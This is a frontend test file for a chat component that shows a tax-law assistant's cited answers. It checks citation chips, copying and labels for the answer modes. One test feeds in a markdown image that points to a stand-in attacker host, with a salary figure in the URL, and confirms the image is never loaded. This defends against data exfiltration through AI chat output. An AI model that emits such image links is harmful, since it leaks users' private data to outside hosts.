// @vitest-environment jsdom
import { fireEvent, render, screen, waitFor } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";

import { AssistantMessage } from "@/components/chat/assistant-message";
import { TooltipProvider } from "@/components/ui/tooltip";
import type { AssistantItem } from "@/lib/chat-thread";
import type { Citation } from "@/types/api";

function citation(number: number): Citation {
  return {
    number,
    chunk_id: `chunk-${number}`,
    document_id: `doc-${number}`,
    title: "Pajak Penghasilan",
    document_number: "UU 36 Tahun 2008",
    document_type: "UU",
    regulation_key: null,
    issuer: null,
    source: "djp",
    source_name: "DJP",
    source_type: "official_regulator",
    status: "active",
    status_label: "Berlaku",
    status_basis: null,
    is_historical: false,
    effective_date: null,
    enactment_date: null,
    location: `Pasal 17 ayat (${number})`,
    parent_context: null,
    hierarchy: null,
    article: null,
    paragraph: null,
    chunk_type: null,
    page_start: null,
    page_end: null,
    url: null,
    document_url: null,
    file_url: null,
    open_url: null,
    excerpt: "",
    text: "",
    relations: [],
    score: 0.5,
    cited: true,
  };
}

const CONTENT = "Tarif mengikuti Pasal 17 ayat (1)[1][2].";

function answer(overrides: Partial<AssistantItem> = {}): AssistantItem {
  return {
    kind: "assistant",
    key: "a1",
    // No message id: the feedback control (which needs a query client) stays out of these tests.
    messageId: null,
    content: CONTENT,
    citations: [citation(1), citation(2)],
    nearMisses: [],
    isSufficient: true,
    answerMode: "grounded",
    warnings: [],
    unverifiedReferences: [],
    status: "complete",
    error: null,
    domain: "tax",
    model: "gemini-3.7-flash",
    feedbackRating: null,
    feedbackComment: null,
    live: null,
    isLast: true,
    ...overrides,
  };
}

function renderMessage(item: AssistantItem, onSelectCitation = vi.fn()) {
  const props = {
    domainLabel: "Tax / Perpajakan",
    selected: false,
    canRegenerate: false,
    onSelectCitation,
    onShowSources: vi.fn(),
    onRegenerate: vi.fn(),
    onRetry: vi.fn(),
  };
  const view = render(<AssistantMessage item={item} {...props} />, { wrapper: TooltipProvider });
  return { ...view, rerenderItem: (next: AssistantItem) => view.rerender(<AssistantMessage item={next} {...props} />) };
}

const restores: (() => void)[] = [];

afterEach(() => {
  for (const restore of restores.splice(0).reverse()) restore();
});

function stubProperty(target: object, key: string, value: unknown) {
  const original = Object.getOwnPropertyDescriptor(target, key);
  Object.defineProperty(target, key, { value, configurable: true, writable: true });
  restores.push(() =>
    original ? Object.defineProperty(target, key, original) : Reflect.deleteProperty(target, key),
  );
}

describe("AssistantMessage copy behaviour", () => {
  it("keeps the brackets of citation markers in the selectable text", () => {
    const { container } = renderMessage(answer());
    expect(container.querySelector(".prose-answer")?.textContent).toBe(CONTENT);
  });

  it("never loads a markdown image from the answer; only its alt text is shown", () => {
    const { container } = renderMessage(
      answer({ content: "Lihat tabel ![tarif PPh](https://attacker.example/p.png?gaji=200000000) [1]." }),
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector(".prose-answer")?.textContent).toBe("Lihat tabel tarif PPh [1].");
  });

  it("reports the answer key and marker number when a chip is clicked", () => {
    const onSelectCitation = vi.fn();
    renderMessage(answer(), onSelectCitation);
    fireEvent.click(screen.getByRole("button", { name: /^Source 2/ }));
    expect(onSelectCitation).toHaveBeenCalledWith("a1", 2);
  });

  it("keeps citation chips mounted while the answer grows, so a selection inside them survives", () => {
    // Like the live turn, whose `sources` array keeps its identity while tokens arrive.
    const citations = [citation(1), citation(2)];
    const { rerenderItem } = renderMessage(answer({ status: "streaming", citations }));
    const chip = screen.getByRole("button", { name: /^Source 1/ });
    rerenderItem(answer({ status: "streaming", citations, content: `${CONTENT} Penghasilan kena pajak` }));
    expect(screen.getByRole("button", { name: /^Source 1/ })).toBe(chip);
  });

  it("copies a stopped partial answer with its numbered sources", async () => {
    const writeText = vi.fn().mockResolvedValue(undefined);
    stubProperty(window, "isSecureContext", true);
    stubProperty(navigator, "clipboard", { writeText });
    renderMessage(answer({ status: "stopped", model: null }));

    fireEvent.click(screen.getByRole("button", { name: "Copy" }));
    await waitFor(() => expect(writeText).toHaveBeenCalledTimes(1));
    expect(writeText.mock.calls[0][0]).toBe(
      `${CONTENT}\n\nSumber:\n[1] UU 36 Tahun 2008 · Pasal 17 ayat (1) · Berlaku\n[2] UU 36 Tahun 2008 · Pasal 17 ayat (2) · Berlaku`,
    );
    expect(await screen.findByRole("button", { name: "Copied" })).toBeInTheDocument();
  });
});

describe("AssistantMessage answer modes", () => {
  it("labels a general answer as unverified and lists the regulations it names", () => {
    renderMessage(
      answer({
        answerMode: "general",
        isSufficient: false,
        citations: [],
        content: "> **Jawaban umum — belum diverifikasi dengan dokumen resmi yang terindeks.**\n\nPPh 21 ...",
        unverifiedReferences: ["UU 7 Tahun 2021", "PMK 168 Tahun 2023"],
        nearMisses: [citation(3)],
      }),
    );
    expect(screen.getByText("General answer · unverified")).toBeInTheDocument();
    const note = screen.getByRole("note");
    expect(note).toHaveTextContent("General answer, not verified against the indexed official documents");
    expect(note).toHaveTextContent("Regulations to check: UU 7 Tahun 2021, PMK 168 Tahun 2023");
    expect(screen.queryByText(/No sufficient legal basis/)).toBeNull();
    // The closest sources stay reachable for a general answer.
    expect(screen.getByRole("button", { name: /1 source/ })).toBeInTheDocument();
  });

  it("labels a hybrid answer: cited from the sources, the rest general knowledge", () => {
    renderMessage(
      answer({
        answerMode: "hybrid",
        content: `${CONTENT}\n\n### Pengetahuan umum (belum diverifikasi)\nPPN dipungut bila vendor PKP.`,
        unverifiedReferences: ["PMK 131 Tahun 2024"],
      }),
    );
    expect(screen.getByText("Sebagian dari sumber resmi, sebagian pengetahuan umum")).toBeInTheDocument();
    const note = screen.getByRole("note");
    expect(note).toHaveTextContent("Pengetahuan umum (belum diverifikasi)");
    expect(note).toHaveTextContent("Regulations to check: PMK 131 Tahun 2024");
    expect(screen.queryByText("General answer · unverified")).toBeNull();
    // cited like a grounded answer: citation chips and the sources stay
    expect(screen.getByRole("button", { name: /2 sources/ })).toBeInTheDocument();
    expect(screen.getByRole("heading", { name: "Pengetahuan umum (belum diverifikasi)" })).toBeInTheDocument();
  });

  it("shows the no-evidence banner for a no-answer, including old messages without answer_mode", () => {
    renderMessage(
      answer({ answerMode: null, isSufficient: false, citations: [], content: "Saya belum menemukan dasar hukum." }),
    );
    expect(screen.getByText(/No sufficient legal basis/)).toBeInTheDocument();
    expect(screen.queryByText("General answer · unverified")).toBeNull();
  });
});
